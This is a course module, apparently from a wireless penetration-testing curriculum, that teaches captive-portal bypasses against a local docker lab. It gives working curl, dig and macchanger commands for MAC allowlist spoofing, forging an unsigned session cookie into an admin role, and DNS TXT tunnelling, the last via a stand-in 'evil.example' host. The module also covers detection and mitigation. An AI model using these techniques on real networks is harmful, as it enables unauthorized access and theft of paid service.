# Attacking Captive Portals

Course: PEN-210 (Wireless Network Attacks) · Module 12 · Level 200 (OSWP)

> Official description: *Learn how to exploit and bypass the login restrictions of a Wi-Fi network.*

Earlier modules attacked the **link layer**: cracking WEP/WPA2 keys (03, 07, 08), exploiting WPS
(09), standing up rogue APs (10), and chasing WPA-Enterprise credentials (11). A **captive portal**
is a different animal. The Wi-Fi itself is usually **open** — anyone can associate and get an IP —
but a gateway in front of the internet refuses to forward your traffic until you satisfy some
condition: click "I agree", enter a voucher, pay, or watch an ad. This is the model you meet in
hotels, airports, coffee shops, trains and conference centres.

Because the radio link is open, the interesting attack surface moves **up the stack** — to DNS, HTTP,
the gateway's authorization logic, and how it tracks "who is allowed through". That logic is almost
always far weaker than the crypto beneath it. A captive portal is a policy enforced by a web
application and a packet filter, and both can be fooled.

The core lab for this module is **fully local and reproducible**: a `docker compose` stack runs a
small captive-portal gateway (source included and readable) that you probe and bypass four different
ways to reach protected flags. **No third-party network, no access point and no radio are needed.**
A short, clearly-marked section explains how each local technique maps to the real RF world — where
"spoof a MAC" means `macchanger` on *your own* adapter against *your own* AP, never anyone else's.

## Learning objectives

By the end of this module you should be able to:

1. **Explain how a captive portal enforces access** — the open-but-gated model, DNS and HTTP
   redirection, the OS captive-portal detection probes, the walled garden, and MAC-based session
   tracking.
2. **Fingerprint a captive portal** from the client side: recognise the redirect behaviour, map which
   destinations are allowed pre-authentication, and identify what the gateway uses as your identity.
3. **Bypass a MAC-based allowlist** by presenting the identity of an already-authorized client, and
   explain why a MAC address is an identifier, not an authenticator.
4. **Forge a weak portal session** (an unsigned/predictable token) to assume a role you were never
   granted.
5. **Reach the internet through the walled garden** using the one protocol almost every portal leaves
   open — DNS — and explain how that becomes a covert tunnel.
6. **Recommend concrete mitigations**: binding sessions to a cryptographically authenticated identity
   rather than a MAC, signing/encrypting session state, closing the DNS path, and enforcing HTTPS.

## Background

### The open-but-gated model

A captive portal network typically works like this:

```
  client            gateway / NAS                 portal web app        Internet
  (open Wi-Fi)      (router + packet filter)       (login UI)
     |                     |                            |                   |
     | associate + DHCP -> | you get an IP immediately  |                   |
     |                     |                            |                   |
     | HTTP GET anything ->| NOT in allowlist?          |                   |
     |                     |   -> redirect to portal --->|                  |
     | <------------------ 302/307 to http://portal/ ----|                  |
     |                     |                            |                   |
     | submit voucher ---->|--------------------------->| validate         |
     |                     | add my MAC to "allowed"    |                   |
     | HTTP GET anything ->| MAC now allowed -> forward --------------------> |
```

Two things stand out. First, you are on the network *before* you authenticate — you have an IP,
layer-2 connectivity to the gateway, and often DNS. Second, the thing the gateway flips from "blocked"
to "allowed" is almost always your **MAC address** (sometimes MAC+IP). That is the whole enforcement
mechanism, and it is the whole weakness.

### DNS and HTTP redirection: how you get "captured"

The gateway has to force an unauthenticated client's web traffic to the portal. It does this with a
combination of **DNS** and **HTTP** tricks:

- **DNS redirection.** The gateway runs (or intercepts) DNS and answers *every* name with the
  portal's IP, so whatever you browse resolves to the login page. Some gateways instead allow real
  DNS resolution but block the resulting TCP connections.
- **HTTP redirection.** Any plaintext HTTP request to a blocked destination is answered by the gateway
  with an HTTP **302/307 redirect** (or a `204`-interception) pointing at the portal URL. This is why
  typing any address "magically" lands you on the login page.

HTTP**S** cannot be transparently redirected — the gateway would have to forge a certificate, which
your browser rejects with a TLS error. That is why portals rely on an *unencrypted* trigger, and why
operating systems help them out (below).

### OS captive-portal detection

Modern operating systems actively probe for a captive portal so they can pop the "Sign in to network"
sheet. Each vendor fetches a known URL over plain HTTP and checks for an exact expected response:

| OS | Probe URL (classic) | Expected "no portal" response |
|----|---------------------|-------------------------------|
| Android | `http://connectivitycheck.gstatic.com/generate_204` | HTTP `204 No Content`, empty body |
| Apple (iOS/macOS) | `http://captive.apple.com/hotspot-detect.html` | body is exactly `Success` |
| Windows | `http://www.msftconnecttest.com/ncsi.txt` | body is exactly `Microsoft NCSI` |

If the probe gets a **redirect** instead of the expected success response, the OS concludes "there is
a captive portal here" and opens the sign-in UI. These probe endpoints are the first thing to poke
when fingerprinting a gateway — their behaviour tells you instantly whether you are behind a portal
and whether you are currently authorized.

### The walled garden

Before you authenticate, the gateway still has to let *some* traffic through, or you could never load
the portal at all. The set of pre-authentication allowed destinations is the **walled garden**. It
always contains the portal itself, and it very often contains more than it should:

- the portal's web/app servers and their CDNs,
- payment processors, ad networks, "free messaging" partners,
- and — crucially — **DNS**. A portal that answers DNS (to perform DNS redirection) has left UDP/53
  reachable, and DNS carries arbitrary data in query names and TXT answers.

Anything reachable pre-auth is attack surface. A generous walled garden is a classic finding.

### MAC-based authorization is the weak foundation

When you finally authenticate, what does the gateway remember? In the overwhelming majority of
consumer and small-business portals: **your MAC address**. Your session "is" an entry in an allow
table keyed by MAC. This has three fatal properties for the defender:

1. **A MAC is public.** It is in the clear in every 802.11 data frame; anyone sniffing the channel
   (Modules 05-06) can read the MACs of every associated, *already-authorized* client.
2. **A MAC is forgeable.** `ip link set ... address` or `macchanger` rewrites your adapter's MAC in
   seconds. Nothing binds the MAC to the device.
3. **A MAC is not a secret, so it cannot be an authenticator.** Copying an authorized client's MAC
   makes the gateway treat *you* as that paid-up client — no voucher required. This is the single most
   common captive-portal bypass in the wild, and the one the OSWP material focuses on.

This module's lab models the gateway's allow-table with an `X-Client-MAC` request header so you can
practise the logic locally over HTTP; the technique section is explicit about what the RF equivalent
is.

### Weak session handling

Portals that *do* issue a session token (a cookie, a URL parameter, a voucher-derived value) often get
it wrong:

- **Unsigned/plaintext tokens.** A cookie like `session=base64({"mac":...,"role":"guest"})` with no
  signature can be decoded, edited (`"role":"admin"`), re-encoded, and replayed. Nothing proves the
  server minted it.
- **Predictable tokens.** Sequential IDs, timestamps, or MD5(MAC) let an attacker guess or compute
  another user's session.
- **No binding.** A token not tied to the TLS channel or to a cryptographic client identity can be
  lifted off the wire (open Wi-Fi!) and reused from another device.

### Putting it together: the attacker's view

```
 unauthenticated client                      what to try
 -----------------------                      -----------------------------------------
 1. GET / -> 302 to portal                    confirm it's a portal; map the redirect
 2. probe OS-detection URLs                    am I authorized? what's allowed pre-auth?
 3. what is my identity? (MAC)                  can I observe/forge an authorized identity?
 4. is DNS reachable pre-auth?                  walled-garden exfil / tunnel
 5. did I get a token? is it signed?            forge/replay a session
```

## Technique walkthroughs

All commands below run against the **local** `docker compose` stack in `lab/` (gateway on
`http://localhost:8080`, DNS resolver on UDP `15353`). They need only `curl`, `dig` and `python3`.
Read them as the methodology; the lab exercises ask you to apply them to retrieve flags.

Throughout, the gateway identifies your device by the MAC it sees. Locally that MAC is supplied by the
`X-Client-MAC` header (the lab's stand-in for the L2 address a real gateway reads off your frames). If
you send no header you are the *unauthorized* device `de:ad:be:ef:00:01`.

### 1. Fingerprint the portal

First, confirm you are captured and see where you get sent:

```bash
curl -s -i http://localhost:8080/ | head -n 12
#   HTTP/1.0 302 Found
#   Location: /portal
```

A GET for *anything* bounces to `/portal` — that is the HTTP-redirection signature. Now check the
OS-detection probes; a redirect (instead of `204`/`Success`/`Microsoft NCSI`) confirms an active
portal and that you are **not** authorized:

```bash
curl -s -o /dev/null -w '%{http_code} %{redirect_url}\n' http://localhost:8080/generate_204
#   302 /portal        <- not authorized (an authorized client would get 204)
```

Enumerate the walled garden — which paths answer without a redirect pre-auth:

```bash
for p in / /portal /terms /status /generate_204 /protected/flag; do
  code=$(curl -s -o /dev/null -w '%{http_code}' http://localhost:8080$p)
  echo "$code  $p"
done
```

Anything that returns `200` pre-auth is inside the walled garden and worth reading. `/status` is the
interesting one here (next technique).

### 2. Bypass the MAC allowlist

A captive portal keyed on MAC will happily serve you if you *are* an already-authorized MAC. First
learn one. On a real network you read it off the air — any associated client's MAC is visible in its
data frames (Modules 05-06). In the lab, the gateway leaks its allow-table via a status endpoint (a
common real-world misconfiguration, and a faithful stand-in for sniffing):

```bash
curl -s http://localhost:8080/status
#   {"authorized_macs": ["aa:bb:cc:00:11:22"], ...}
```

Now present that MAC as your own and request the protected resource. No voucher, no login:

```bash
curl -s -H 'X-Client-MAC: aa:bb:cc:00:11:22' http://localhost:8080/protected/flag
```

**Why it works:** the gateway treats the MAC as proof of authorization. It is not — it is a public,
spoofable identifier. You inherited the authorized client's access by claiming its identity.

> **RF equivalent (your own gear only).** Sniff your own network to find your own second device's MAC,
> then on your attacking adapter:
> ```bash
> sudo ip link set wlan0 down
> sudo macchanger -m aa:bb:cc:00:11:22 wlan0     # the MAC you observed
> sudo ip link set wlan0 up
> ```
> Never do this against clients or networks you do not own — it is both a MAC collision on a live
> network and, against third parties, illegal.

### 3. Forge a weak session token

Log in legitimately first with the guest voucher the lab provides, and inspect the cookie you get:

```bash
curl -s -i -X POST -H 'X-Client-MAC: de:ad:be:ef:00:01' \
  --data 'voucher=GUEST-7F3A' http://localhost:8080/portal/login | grep -i set-cookie
#   Set-Cookie: session=eyJtYWMiOiAiZGU6YWQ6YmU6ZWY6MDA6MDEiLCAicm9sZSI6ICJndWVzdCJ9
```

That cookie is just base64url of JSON — no signature. Decode it:

```bash
echo 'eyJtYWMiOiAiZGU6YWQ6YmU6ZWY6MDA6MDEiLCAicm9sZSI6ICJndWVzdCJ9' | base64 -d
#   {"mac": "de:ad:be:ef:00:01", "role": "guest"}
```

Mint your own with `role` set to `admin` and present it:

```bash
TOKEN=$(python3 -c 'import base64,json; print(base64.urlsafe_b64encode(json.dumps({"mac":"de:ad:be:ef:00:01","role":"admin"}).encode()).decode())')
curl -s -H "Cookie: session=$TOKEN" http://localhost:8080/protected/admin
```

**Why it works:** the token carries the authorization claim (`role`) but nothing authenticates that
the server issued it. A signed token (HMAC) or server-side session store would reject the forgery.

### 4. Walk out through the walled-garden DNS

Even with web traffic blocked, the gateway answers DNS so it can redirect you — which means UDP/53 is
an open channel in and out. Query the lab resolver's TXT record to pull data through it:

```bash
dig @127.0.0.1 -p 15353 flag.portal.lab TXT +short
#   "OSWP210{...}"
```

**Why it matters:** a TXT answer can carry arbitrary bytes *out*, and query labels
(`<base32-data>.tunnel.evil.example`) carry arbitrary bytes *in*. Chained, that is a full bidirectional
tunnel — exactly what tools like `iodine` and `dns2tcp` build to get free internet through a portal
that "only" allows DNS. The lab's single TXT lookup is the concept in miniature; the real tool just
automates the encoding and reassembly.

### 5. Chain it: spoofed MAC + forged session

The best-protected resource needs *both* an authorized MAC **and** an admin session. Neither bypass
alone is enough, so combine techniques 2 and 3:

```bash
TOKEN=$(python3 -c 'import base64,json; print(base64.urlsafe_b64encode(json.dumps({"mac":"aa:bb:cc:00:11:22","role":"admin"}).encode()).decode())')
curl -s -H 'X-Client-MAC: aa:bb:cc:00:11:22' -H "Cookie: session=$TOKEN" \
  http://localhost:8080/protected/vault
```

The response is the final flag plus a note identifying which single control, if fixed, would have
stopped the whole chain.

## Tools reference

Pin these for reproducibility; the lab's `docker compose` pins its own image tags.

| Tool | Version | Role in this module | One-line example |
|------|---------|---------------------|------------------|
| Docker Engine | `24+` | runs the local portal + DNS stack | `docker compose up -d --build` |
| Docker Compose | v2 (`docker compose`) | orchestrates the two services | `docker compose down -v` |
| curl | any recent | probe and bypass the HTTP portal | `curl -s -H 'X-Client-MAC: ...' http://localhost:8080/` |
| dig (bind9 `dnsutils`) | any recent | query the walled-garden DNS | `dig @127.0.0.1 -p 15353 flag.portal.lab TXT +short` |
| python3 | 3.8+ | encode/decode the session token | `python3 -c 'import base64,json; ...'` |
| macchanger | `1.7.0` | *RF equivalent only*, your own adapter | `sudo macchanger -m <MAC> wlan0` |

Client-side signatures to recognise a captive portal:

| Signal | Meaning |
|--------|---------|
| Any HTTP GET returns `302/307` to one fixed URL | HTTP-redirection portal |
| Every hostname resolves to the same IP | DNS-redirection portal |
| OS probe URL returns a redirect, not `204`/`Success`/`Microsoft NCSI` | active portal, you are unauthorized |
| TLS errors on every HTTPS site but HTTP redirects | gateway cannot MITM HTTPS, relies on HTTP trigger |
| DNS resolves but TCP connects fail | DNS-open walled garden (tunnel candidate) |

## Common pitfalls

- **Treating the MAC as an authenticator.** The MAC tells the gateway *which* device, never *whether*
  that device paid. Reading an authorized client's MAC off the air and cloning it is the point, not a
  detail.
- **Expecting to redirect HTTPS.** A portal can only transparently capture plaintext HTTP. If a
  learner "tests" a portal by browsing an HTTPS site and sees a cert error, that is the portal failing
  to MITM — use an HTTP probe instead.
- **Forgetting you are already on the LAN.** Pre-auth you still have layer-2 reachability to the
  gateway and often to other clients. DNS, mDNS, and sometimes the whole local subnet are in scope
  before you ever log in.
- **Persisting the spoofed MAC on a live network.** Two devices with the same MAC on one AP collide.
  In the lab it is just a header; on real gear only ever clone a MAC you own, and change it back.
- **Assuming a cookie is opaque.** A base64 blob is not encryption. Always decode a session token
  before concluding it is secure; the absence of a signature is the finding.
- **Overlooking the DNS path as benign.** "DNS is allowed" sounds harmless; it is a full data channel.
  A portal that answers arbitrary DNS pre-auth can be tunnelled through.

## Detection and mitigation

Every bypass in this module traces back to the same root cause: **the gateway authorizes an identity
it cannot authenticate, and tracks it with state it does not protect.** Fixing it means replacing
weak identity and weak state with strong versions.

- **Do not rely on the MAC as the authorization anchor.** A MAC is a public, spoofable identifier.
  Where the threat model demands real device identity, authenticate at layer 2 with **WPA2/WPA3-
  Enterprise (802.1X)** or **Passpoint/Hotspot 2.0**, so the "session" is bound to credentials or a
  certificate rather than an address anyone can read and clone. If a portal must stay open, treat MAC
  authorization as convenience only and layer the controls below on top.
- **Bind the session to a cryptographic identity and protect its state.** Issue session tokens that
  are **signed or encrypted server-side** (HMAC or authenticated encryption, or an opaque random ID
  backed by a server-side store) so they cannot be decoded, edited or forged. Bind the token to the
  authenticated session and, ideally, to the TLS channel — never let `role`/entitlement live in
  client-editable plaintext.
- **Serve the portal, and everything after it, over HTTPS (HSTS).** Encryption stops an attacker on
  the open Wi-Fi from lifting a valid session cookie off the air and replaying it from another device,
  and it stops credential/voucher capture. Yes, the *initial* capture of a browser still needs an
  unencrypted trigger, but the portal UI, the login POST and all authenticated traffic must be TLS.
- **Shrink the walled garden and close the DNS path.** Allow only the exact hosts the portal needs
  pre-auth. Do not run an open recursive resolver reachable by unauthenticated clients; restrict
  pre-auth DNS to answering the portal redirect and nothing else, rate-limit it, and alert on the
  high-entropy query names and TXT traffic that mark a tunnel.
- **Expire and re-validate.** Time-box sessions, tie them to a single device/session, and invalidate
  on disconnect so a cloned MAC cannot ride an old authorization indefinitely.

Detection, operationally:

- **MAC collisions / duplicate associations** — two stations claiming one MAC, or an authorized MAC
  suddenly associating from a different radio, is a strong clone signal. A WIDS (Kismet, Module 14)
  flags it.
- **DNS anomaly detection** — long, high-entropy, or high-volume query names and unusual TXT volume
  from pre-auth clients indicate tunnelling (`iodine`/`dns2tcp`).
- **Session-token anomalies** — tokens that fail signature validation, or the same token presented
  from multiple IPs/MACs, indicate forgery or replay.

MITRE ATT&CK mappings: cloning an authorized MAC to inherit access aligns with **Valid Accounts
(T1078)** and spoofing identity under **T1036**; DNS tunnelling through the walled garden is
**Application Layer Protocol: DNS (T1071.004)** / **Exfiltration Over Alternative Protocol (T1048)**.

## Key takeaways

- A captive portal gates an **open** network at layer 3+; the real attack surface is **DNS, HTTP and
  the gateway's authorization logic**, not the (absent) link-layer crypto.
- Portals capture clients with **DNS and HTTP redirection** and are revealed by the **OS detection
  probes** (`/generate_204`, `captive.apple.com`, `ncsi.txt`); a redirect there means "portal, not
  authorized".
- Authorization is almost always keyed on the **MAC address** — a public, forgeable identifier.
  Cloning an **already-authorized** client's MAC is the canonical bypass.
- **Weak session tokens** (unsigned/plaintext/predictable) can be decoded and **forged** to escalate
  role or impersonate another user.
- The **walled garden** usually leaves **DNS** open, which is a full covert channel — the basis of
  `iodine`/`dns2tcp` tunnels.
- The fix is strong identity and strong state: **don't trust the MAC, sign/encrypt session state, run
  everything over HTTPS**, and starve the DNS tunnel.

## Further reading

- RFC 8952 — *Captive Portal Architecture*. <https://www.rfc-editor.org/rfc/rfc8952>
- RFC 8910 — *Captive-Portal Identification in DHCP and Router Advertisements*.
  <https://www.rfc-editor.org/rfc/rfc8910>
- RFC 8908 — *Captive Portal API*. <https://www.rfc-editor.org/rfc/rfc8908>
- RFC 1035 — *Domain Names — Implementation and Specification* (TXT records, message format).
  <https://www.rfc-editor.org/rfc/rfc1035>
- iodine — IP-over-DNS tunnelling (reference implementation of the concept in Technique 4).
  <https://github.com/yarrick/iodine>
- OWASP, *Session Management Cheat Sheet* (signing/opaque tokens, binding).
  <https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html>
- Wi-Fi Alliance, *Passpoint / Hotspot 2.0* — authenticated onboarding as the alternative to open
  portals. <https://www.wi-fi.org/discover-wi-fi/passpoint>
- MITRE ATT&CK: Valid Accounts (T1078), Application Layer Protocol: DNS (T1071.004), Exfiltration Over
  Alternative Protocol (T1048). <https://attack.mitre.org/>
